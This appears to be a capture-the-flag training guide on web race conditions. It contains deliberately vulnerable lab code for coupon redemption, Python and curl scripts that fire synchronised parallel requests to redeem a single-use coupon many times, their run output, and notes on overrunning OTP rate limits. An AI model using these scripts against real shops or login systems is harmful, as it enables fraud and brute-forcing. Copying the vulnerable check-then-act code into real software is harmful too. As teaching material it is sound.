# Race Conditions (Web)

> **Category:** Web · Logic · **Difficulty:** Intermediate · **Lab demo:** `solves/s30_race.py` (verified ✔)
> **Related:** [39 Business logic](../../challenge-types/business-logic-vulnerabilities/README.md) · PWN: race conditions and TOCTOU (memory/file level)
> **Practice first:** exercise W30 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The server checks a condition and then acts on it as two separate steps (**check-then-act**). Requests that arrive together can all pass the check before any of them records the action, so a "once only" action happens many times.
- **Objective:** Redeem a coupon or bonus repeatedly, overdraw a balance, bypass rate limits, or win other state limits.
- **Concepts:** Concurrency, critical sections, time-of-check vs time-of-use (TOCTOU), atomic database operations, request synchronisation.
- **Why organisers use it:** It's an invisible bug that only appears under parallel load, and it tests whether you can script real concurrency.
- **Difficulty:** Intermediate. Advanced when the window is microseconds (single-packet attack needed).

## Recognition
- **Features:** one-time coupons, gift cards, referral bonuses, "claim reward", withdrawals with a balance check, voting/likes limited to one, rate-limited OTP or login attempts, file upload-then-validate.
- **Descriptions:** "Each coupon can only be used once", "You need 50 credits", "Only one free trial per account".
- **Signals:** Slow endpoints (processing takes noticeable time); the response shows a counter or balance; source contains `if not used: … sleep/DB call … mark used`.

## Prerequisites
- **Essential:** The race window is the time between the check (`if code in redeemed`) and the write (`redeemed.add(code)`). More parallel requests landing inside the window means more wins.
- **Helpful:**
  - Start all requests **at the same moment** (threading barrier, Burp "send group in parallel", Turbo Intruder's gate).
  - Web servers must process requests concurrently (multi-threaded/async/multi-worker) for this to work.
  - Fixes: atomic operations (`UPDATE … WHERE used=0` and check rows affected), locks, unique DB constraints.
- **Advanced:** HTTP/2 **single-packet attack** (all requests complete in one TCP packet, which removes network jitter); last-byte synchronisation for HTTP/1.1; multi-endpoint races (state shared between different endpoints).

## Tools
| Tool | Use | Note |
|---|---|---|
| Python `threading` + `Barrier` | Release N requests together | see solve; simple and reliable for wide windows |
| Burp Repeater: "Send group in parallel" | Built-in single-packet attack (HTTP/2) or last-byte sync (HTTP/1) | Community edition supports it |
| Turbo Intruder (Burp extension) | Thousands of synchronised requests | `race-single-packet-attack.py` template |
| `asyncio` + `httpx` | High-concurrency scripts | — |

### Scripts and automation
- **Reusable race helper:**
  ```python
  import threading, requests
  def race(n, fn):
      b, out = threading.Barrier(n), []
      def w():
          b.wait(); out.append(fn())
      ts = [threading.Thread(target=w) for _ in range(n)]
      [t.start() for t in ts]; [t.join() for t in ts]
      return out
  codes = race(20, lambda: requests.post(URL, data={"code": "WELCOME10"}).status_code)
  print(sorted(codes))
  ```
- **Burp:** add 20 copies of the request to a tab group → right-click the group → *Send group (parallel)*.

## Solving workflow
1. **Identify a limited action** and observe the normal behaviour: the second attempt is refused.
2. **Reset state** if possible (new coupon, new account) so each attempt is clean.
3. **Fire N identical requests simultaneously** (barrier/threads or Burp parallel group). Start with N = 10–20.
4. **Count successes** (status codes, balance) and compare to the allowed number.
5. **If no extra success:** increase N, use the single-packet attack (smaller jitter), or look for a slower variant of the endpoint that widens the window.
6. **Use the gained state** (balance, credits) to reach the flag.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Welcome! Redeem WELCOME10 once for 10 credits. The flag costs 50."* Target: `http://localhost:5000/race/`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:race_redeem -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.post("/race/redeem")
def race_redeem():
    code = request.form.get("code", "")
    if code != "WELCOME10":
        return {"error": "bad code"}, 400
    if code in WALLET["redeemed"]:                            # check ...
        return {"error": "already redeemed"}, 409
    time.sleep(0.2)                                           # ... (slow DB call) ...
    WALLET["balance"] += 10                                   # ... then act
    WALLET["redeemed"].add(code)
    return {"balance": WALLET["balance"]}
```
<!-- END lab-source routes/auth.py:race_redeem -->

**Solve script:**
<!-- BEGIN demo-code s30 -->
_File: `challenges/web/scripts/lab/solves/s30_race.py`_

```python
"""30 Race condition: a single-use coupon redeemed many times by sending requests in parallel
inside the check-then-act window."""
import threading
import requests
from common import BASE, step, show, find_flag, done

requests.post(f"{BASE}/race/reset")
step("Sequential: second redemption is refused")
show("1st", requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"}).json())
show("2nd", requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"}).json())
requests.post(f"{BASE}/race/reset")

step("Parallel: 10 threads released at the same moment by a barrier")
N = 10
barrier = threading.Barrier(N)
results = []


def worker():
    barrier.wait()
    r = requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"})
    results.append(r.status_code)


ts = [threading.Thread(target=worker) for _ in range(N)]
for t in ts:
    t.start()
for t in ts:
    t.join()
show("status codes", sorted(results))
r = requests.get(f"{BASE}/race/buy-flag")
show("buy", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s30 -->

**Actual output:**
<!-- BEGIN demo-output s30 -->
```text
$ python3 solves/s30_race.py
[*] Sequential: second redemption is refused
    1st: {'balance': 10}
    2nd: {'error': 'already redeemed'}
[*] Parallel: 10 threads released at the same moment by a barrier
    status codes: [200, 200, 200, 200, 200, 200, 200, 200, 200, 200]
    buy: {'flag': 'FLAG{check_then_act_is_racy}'}
[+] FLAG: FLAG{check_then_act_is_racy}
```
<!-- END demo-output s30 -->

**Interpretation:** Sequentially the coupon works once (balance 10, then "already redeemed"). With 10 threads released by a barrier, **all 10 returned 200**: every request passed the `in redeemed` check during the 0.2 s window before any of them added the code. The balance reached ≥50 and buying the flag succeeded.

**Why it works:** The check and the update aren't atomic. The defence is to make them one operation: a lock around the critical section, or a database statement such as `UPDATE coupons SET used=1 WHERE code=? AND used=0` followed by checking that exactly one row changed.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s30 -->
_File: `challenges/web/scripts/lab/solves/s30_race.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 30 Race condition from a Kali terminal: fire 10 redeem requests at once with xargs -P (or curl --parallel).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -X POST $T/race/reset >/dev/null
echo "[*] sequential: $(curl -s -X POST -d code=WELCOME10 $T/race/redeem) / $(curl -s -X POST -d code=WELCOME10 $T/race/redeem)"
curl -s -X POST $T/race/reset >/dev/null
seq 10 | xargs -P 10 -I{} curl -s -o /dev/null -w '%{http_code}\n' -X POST -d code=WELCOME10 $T/race/redeem | sort | uniq -c
curl -s $T/race/buy-flag | tee /tmp/wk/w30; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w30 | head -1)"
```
<!-- END demo-kali s30 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s30 -->
```text
$ bash solves/s30_race.sh
[*] sequential: {"balance":10} / {"error":"already redeemed"}
     10 200
{"flag":"FLAG{check_then_act_is_racy}"}

[+] FLAG: FLAG{check_then_act_is_racy}
```
<!-- END demo-kali-output s30 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Sequential "parallelism":** a for-loop with `requests` is not concurrent. Use threads, async, or Burp groups.
- **Connection setup jitter:** creating connections inside the thread after the barrier adds delay. Pre-warm sessions, or use single-packet attacks for tight windows.
- **Single-threaded server:** some dev servers process one request at a time, so there's no race. Check the challenge's deployment (gunicorn workers, threaded=True).
- **Not resetting state:** an already-used coupon makes every attempt fail.
- **Dead end:** 0 extra successes over several attempts with single-packet sync. The operation is probably atomic.

### Advanced techniques and variations
- **Multi-endpoint races:** e.g. add an item to the cart *while* checkout validates the total.
- **Limit-overrun on rate limits:** parallel OTP guesses before the attempt counter increments.
- **Partial-construction races:** access an object (account, upload) between creation and initialisation (e.g. before a role or a validation is applied).
- **File-upload race:** fetch the uploaded file repeatedly while the server validates and deletes it ([19](../../challenge-types/file-upload-vulnerabilities/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | "only once" actions, balances, coupons, slow endpoints |
| **First 3 actions** | confirm the normal limit · reset state · fire 10–20 synchronised requests |
| **Tools** | Python Barrier/threads, Burp parallel group, Turbo Intruder |
| **Key pattern** | `threading.Barrier(n)` → all `requests.post` at once → count 200s |
| **Next steps** | spend the gained state → flag |
| **Pitfalls** | sequential loops, single-threaded servers, stale state |
